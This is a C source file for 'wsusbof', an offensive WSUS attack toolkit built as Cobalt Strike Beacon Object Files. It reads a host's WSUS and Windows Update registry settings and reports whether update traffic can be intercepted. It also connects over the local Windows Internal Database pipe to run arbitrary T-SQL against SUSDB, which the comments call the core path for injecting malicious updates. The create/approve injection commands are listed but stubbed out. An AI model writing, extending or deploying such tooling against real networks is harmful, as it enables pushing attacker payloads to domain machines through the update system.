/*
 * wsusbof — WSUS attack toolkit as Beacon Object Files.
 *
 * Actions:
 *   locate                      - dump this host's WSUS server + WU client config
 *   test                        - TDS handshake probe against the local WID pipe
 *   query                       - arbitrary T-SQL against the local WID pipe
 *   create / approve / check / delete - SUSDB injection (step 2)
 */

#include <windows.h>
#include "beacon.h"

/* single translation unit: the TDS stack is compiled in with the BOF */
#include "../tds/tds.c"

/* ---------------- DFR ---------------- */
DECLSPEC_IMPORT LONG   WINAPI ADVAPI32$RegOpenKeyExA(HKEY, LPCSTR, DWORD, REGSAM, PHKEY);
DECLSPEC_IMPORT LONG   WINAPI ADVAPI32$RegQueryValueExA(HKEY, LPCSTR, LPDWORD, LPDWORD, LPBYTE, LPDWORD);
DECLSPEC_IMPORT LONG   WINAPI ADVAPI32$RegEnumValueA(HKEY, DWORD, LPSTR, LPDWORD, LPDWORD, LPDWORD, LPBYTE, LPDWORD);
DECLSPEC_IMPORT LONG   WINAPI ADVAPI32$RegCloseKey(HKEY);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$GetProcessHeap(void);
DECLSPEC_IMPORT LPVOID WINAPI KERNEL32$HeapAlloc(HANDLE, DWORD, SIZE_T);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$HeapFree(HANDLE, DWORD, LPVOID);

#define HALLOC(sz) KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, (SIZE_T)(sz))
#define HFREE(p)   KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, (p))

/* ---------------- tiny string helpers (no CRT) ---------------- */
/* xstrlen/xmemcpy/xmalloc/xfree come from the inlined TDS stack (tds.c) */
static int xstreq(const char *a, const char *b)
{
    if (!a || !b) return 0;
    while (*a && *b && *a == *b) { a++; b++; }
    return *a == 0 && *b == 0;
}

static int xstrcontains(const char *hay, const char *needle)
{
    unsigned int hl, nl, i, j;
    if (!hay || !needle) return 0;
    hl = xstrlen(hay); nl = xstrlen(needle);
    if (nl == 0 || hl < nl) return 0;
    for (i = 0; i + nl <= hl; i++) {
        for (j = 0; j < nl && hay[i + j] == needle[j]; j++) ;
        if (j == nl) return 1;
    }
    return 0;
}

/* ---------------- usage ---------------- */
static void usage(void)
{
    BeaconPrintf(CALLBACK_OUTPUT, "wsusbof — WSUS attack toolkit (BOF)");
    BeaconPrintf(CALLBACK_OUTPUT, "  wsusbof locate                                 : dump WSUS server + WU client config of this host");
    BeaconPrintf(CALLBACK_OUTPUT, "  wsusbof test [pipe] [db]                       : TDS handshake + SELECT @@VERSION over the WID pipe");
    BeaconPrintf(CALLBACK_OUTPUT, "  wsusbof query [pipe] [db] \"<sql>\"             : run arbitrary T-SQL against the WID pipe");
    BeaconPrintf(CALLBACK_OUTPUT, "  wsusbof create <title> <author> <kb> <payload>  : inject update into SUSDB   [TDS, in progress]");
    BeaconPrintf(CALLBACK_OUTPUT, "  wsusbof approve <updateid> <computer>         : approve update for target   [TDS, in progress]");
    BeaconPrintf(CALLBACK_OUTPUT, "  wsusbof check                                  : list injected updates       [TDS, in progress]");
    BeaconPrintf(CALLBACK_OUTPUT, "  wsusbof delete <updateid>                     : roll back injected update   [TDS, in progress]");
}

/* ---------------- registry value printing ---------------- */
static void print_value(const char *name, DWORD type, BYTE *data, DWORD len, DWORD cap)
{
    switch (type) {
    case REG_SZ:
    case REG_EXPAND_SZ:
        /* registry data is not guaranteed NUL-terminated */
        if (len < cap) data[len] = 0;
        else data[cap - 1] = 0;
        BeaconPrintf(CALLBACK_OUTPUT, "    %-28s : %s", name, (const char *)data);
        break;
    case REG_DWORD:
        if (len >= 4) {
            DWORD v = *(DWORD *)data;
            BeaconPrintf(CALLBACK_OUTPUT, "    %-28s : %u (0x%x)", name, v, v);
        }
        break;
    case REG_QWORD:
        if (len >= 8) {
            DWORD lo = *(DWORD *)data;
            DWORD hi = *(DWORD *)(data + 4);
            BeaconPrintf(CALLBACK_OUTPUT, "    %-28s : 0x%08x%08x", name, hi, lo);
        }
        break;
    default:
        BeaconPrintf(CALLBACK_OUTPUT, "    %-28s : (type %u, %u bytes)", name, type, len);
        break;
    }
}

/* Dump every value under HKLM\<path>. Returns 1 if the key exists. */
static int dump_key(const char *label, const char *path)
{
    HKEY hk = NULL;
    LONG rc;
    DWORD idx = 0;
    char *name = NULL;
    BYTE *data = NULL;
    DWORD cap = 65537; /* +1: room to force-terminate REG_SZ */

    rc = ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, path, 0, KEY_QUERY_VALUE, &hk);
    if (rc != ERROR_SUCCESS) {
        BeaconPrintf(CALLBACK_OUTPUT, "[-] %s: key not present (HKLM\\%s)", label, path);
        return 0;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[*] %s (HKLM\\%s)", label, path);

    name = (char *)HALLOC(1024);
    data = (BYTE *)HALLOC(cap);
    if (!name || !data) {
        BeaconPrintf(CALLBACK_ERROR, "[!] out of memory");
        goto out;
    }

    for (;;) {
        DWORD nameLen = 1024;
        DWORD dataLen = cap;
        DWORD type = 0;

        rc = ADVAPI32$RegEnumValueA(hk, idx, name, &nameLen, NULL, &type, data, &dataLen);
        if (rc == ERROR_NO_MORE_ITEMS)
            break;
        if (rc == ERROR_MORE_DATA) {
            BeaconPrintf(CALLBACK_OUTPUT, "    (value %u skipped: buffer too small)", idx);
            idx++;
            continue;
        }
        if (rc != ERROR_SUCCESS)
            break;

        print_value(name, type, data, dataLen, cap);
        idx++;
    }

    if (idx == 0)
        BeaconPrintf(CALLBACK_OUTPUT, "    (no values)");

out:
    if (name) HFREE(name);
    if (data) HFREE(data);
    ADVAPI32$RegCloseKey(hk);
    return 1;
}

/* ---------------- locate ---------------- */
static void action_locate(void)
{
    HKEY hk = NULL;
    DWORD type = 0, len = 0;
    int server_present;

    BeaconPrintf(CALLBACK_OUTPUT, "=== wsusbof locate: WSUS posture of this host ===");

    server_present = dump_key("WSUS server config",
                              "SOFTWARE\\Microsoft\\Update Services\\Server\\Setup");
    dump_key("WU policy (domain)", "SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate");
    dump_key("WU policy / Auto Update", "SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate\\AU");

    /* --- server-side interpretation: which DB backend? --- */
    if (server_present &&
        ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Update Services\\Server\\Setup",
                               0, KEY_QUERY_VALUE, &hk) == ERROR_SUCCESS) {
        char vServer[600];
        len = sizeof(vServer);
        if (ADVAPI32$RegQueryValueExA(hk, "SqlServerName", NULL, &type, (LPBYTE)vServer, &len) == ERROR_SUCCESS) {
            vServer[len < sizeof(vServer) ? len : sizeof(vServer) - 1] = 0;
            if (xstrcontains(vServer, "##WID"))
                BeaconPrintf(CALLBACK_OUTPUT, "[*] WSUS backend: Windows Internal Database -> local pipe \\\\.\\pipe\\MICROSOFT##WID\\tsql\\query (run create/approve from this host)");
            else if (xstrcontains(vServer, "##SSEE"))
                BeaconPrintf(CALLBACK_OUTPUT, "[*] WSUS backend: legacy WID (WSUS 3.0 era) -> local pipe \\\\.\\pipe\\MSSQL$MICROSOFT##SSEE\\sql\\query");
            else
                BeaconPrintf(CALLBACK_OUTPUT, "[*] WSUS backend: full SQL instance '%s' (remote TDS possible)", vServer);
        }
        ADVAPI32$RegCloseKey(hk);
    }

    /* --- client-side interpretation: where does this host's WU traffic go? --- */
    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate",
                               0, KEY_QUERY_VALUE, &hk) == ERROR_SUCCESS) {
        char wuServer[600];
        len = sizeof(wuServer);
        if (ADVAPI32$RegQueryValueExA(hk, "WUServer", NULL, &type, (LPBYTE)wuServer, &len) == ERROR_SUCCESS) {
            wuServer[len < sizeof(wuServer) ? len : sizeof(wuServer) - 1] = 0;
            BeaconPrintf(CALLBACK_OUTPUT, "[*] This host's WU traffic -> %s", wuServer);
            if (xstrcontains(wuServer, "http://"))
                BeaconPrintf(CALLBACK_OUTPUT, "[*] Scheme is HTTP -> MITM interception viable in this segment");
            else if (xstrcontains(wuServer, "https://"))
                BeaconPrintf(CALLBACK_OUTPUT, "[*] Scheme is HTTPS -> interception needs a cert valid for that host (ESC17-class)");
        }

        {
            DWORD useWu = 0;
            len = 4;
            if (ADVAPI32$RegQueryValueExA(hk, "UseWUServer", NULL, &type, (LPBYTE)&useWu, &len) == ERROR_SUCCESS &&
                useWu == 1)
                BeaconPrintf(CALLBACK_OUTPUT, "[*] UseWUServer=1 -> WU traffic is pinned to the WSUS server (not Microsoft Update)");
        }
        ADVAPI32$RegCloseKey(hk);
    }

    BeaconPrintf(CALLBACK_OUTPUT, "=== locate complete ===");
}

/* ---------------- test (TDS smoke) ----------------
 * wsusbof test [pipe-name] [database]
 * Opens the WID named pipe, runs the full TDS handshake (PRELOGIN +
 * LOGIN7/SSPI + batch) and prints SELECT @@VERSION. This is the wire-level
 * verification entry point — run it on the WSUS host itself.
 */
static unsigned short *a2u_alloc(const char *s)
{
    unsigned int n = xstrlen(s), i;
    unsigned short *w = (unsigned short *)xmalloc((size_t)(n + 1) * 2);
    if (!w) return NULL;
    for (i = 0; i < n; i++) w[i] = (unsigned short)s[i];
    w[n] = 0;
    return w;
}

static void print_result_messages(tds_result *r)
{
    tds_msg *m;
    for (m = r->errors; m; m = m->next)
        BeaconPrintf(CALLBACK_ERROR, "[!] SQL error %ld sev %d: %s", m->msgno, m->severity, m->text);
    for (m = r->infos; m; m = m->next)
        BeaconPrintf(CALLBACK_OUTPUT, "[i] %s", m->text);
}

static void action_test(datap *parser)
{
    char *pipe = BeaconDataExtract(parser, NULL);
    char *db   = BeaconDataExtract(parser, NULL);
    tds_conn *c = NULL;
    tds_result *r = NULL;
    unsigned short *sql = NULL;
    int rc, i;

    if (!pipe || !*pipe) pipe = "\\\\.\\pipe\\MICROSOFT##WID\\tsql\\query";
    if (!db || !*db)     db   = "SUSDB";

    BeaconPrintf(CALLBACK_OUTPUT, "[*] wsusbof test: pipe=%s db=%s", pipe, db);

    rc = tds_connect_pipe(pipe, db, &c);
    if (rc != TDS_OK) {
        BeaconPrintf(CALLBACK_ERROR, "[!] connect/handshake failed (%d): %s", rc, tds_last_error(c));
        tds_close(c);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] TDS login OK (PRELOGIN + SSPI + LOGINACK)");

    sql = a2u_alloc("SELECT @@VERSION");
    if (!sql) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); tds_close(c); return; }

    rc = tds_sqlbatch(c, sql, &r, NULL);
    xfree(sql);
    if (r) {
        print_result_messages(r);
        for (i = 0; i < 16; i++)
            if (r->cells[i]) BeaconPrintf(CALLBACK_OUTPUT, "[+] %s", r->cells[i]);
        tds_result_free(r);
    }
    if (rc != TDS_OK) {
        if (rc != TDS_ERR_SQLERROR)
            BeaconPrintf(CALLBACK_ERROR, "[!] batch failed (%d): %s", rc, tds_last_error(c));
        tds_close(c);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] batch OK — TDS stack verified against live WID");
    tds_close(c);
}

/* ---------------- query (arbitrary T-SQL) ----------------
 * wsusbof query [pipe] [db] "<sql>"
 * Runs any T-SQL batch against the local WID and streams rows. This is
 * the core capability: step-two SUSDB work (schema introspection and the
 * injection sequences) runs through this path.
 */
static void row_printer(tds_result *r, unsigned int ncols)
{
    unsigned int i;
    BeaconPrintf(CALLBACK_OUTPUT, "  > ");
    for (i = 0; i < ncols && i < 16; i++)
        BeaconPrintf(CALLBACK_OUTPUT, "%s%s", r->cells[i] ? r->cells[i] : "NULL",
                     (i + 1 < ncols && i + 1 < 16) ? " | " : "");
}

static void action_query(datap *parser)
{
    char *pipe = BeaconDataExtract(parser, NULL);
    char *db   = BeaconDataExtract(parser, NULL);
    char *sql  = BeaconDataExtract(parser, NULL);
    tds_conn *c = NULL;
    tds_result *r = NULL;
    unsigned short *wsql = NULL;
    int rc;

    if (!sql || !*sql) {
        BeaconPrintf(CALLBACK_ERROR, "[!] usage: wsusbof query [pipe] [db] \"<sql>\"");
        return;
    }
    if (!pipe || !*pipe) pipe = "\\\\.\\pipe\\MICROSOFT##WID\\tsql\\query";
    if (!db || !*db)     db   = "SUSDB";

    BeaconPrintf(CALLBACK_OUTPUT, "[*] wsusbof query: db=%s sql=%s", db, sql);

    rc = tds_connect_pipe(pipe, db, &c);
    if (rc != TDS_OK) {
        BeaconPrintf(CALLBACK_ERROR, "[!] connect/handshake failed (%d): %s", rc, tds_last_error(c));
        tds_close(c);
        return;
    }

    wsql = a2u_alloc(sql);
    if (!wsql) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); tds_close(c); return; }

    rc = tds_sqlbatch(c, wsql, &r, row_printer);
    xfree(wsql);
    if (r) {
        print_result_messages(r);
        if (rc == TDS_OK)
            BeaconPrintf(CALLBACK_OUTPUT, "[+] %lu row(s)", r->row_count);
        tds_result_free(r);
    }
    if (rc != TDS_OK && rc != TDS_ERR_SQLERROR)
        BeaconPrintf(CALLBACK_ERROR, "[!] batch failed (%d): %s", rc, tds_last_error(c));
    tds_close(c);
}

/* ---------------- entrypoint ---------------- */
void go(char *args, int alen)
{
    datap parser;
    char *action = NULL;

    if (alen <= 0 || !args) {
        usage();
        return;
    }

    parser.original = NULL;
    parser.buffer = args;
    parser.length = alen;
    parser.size = alen;

    /* NOTE: initialize via BeaconDataParse (beacon.h) in the real loader path;
     * manual init above keeps the struct off .bss in case a loader skips parse. */
    BeaconDataParse(&parser, args, alen);

    action = BeaconDataExtract(&parser, NULL);
    if (!action || !*action) {
        usage();
        return;
    }

    if (xstreq(action, "locate")) {
        action_locate();
    } else if (xstreq(action, "test")) {
        action_test(&parser);
    } else if (xstreq(action, "query")) {
        action_query(&parser);
    } else if (xstreq(action, "create") ||
               xstreq(action, "approve") ||
               xstreq(action, "check") ||
               xstreq(action, "delete")) {
        BeaconPrintf(CALLBACK_ERROR, "[!] action '%s' not implemented yet", action);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "[!] unknown action: %s", action);
        usage();
    }
}
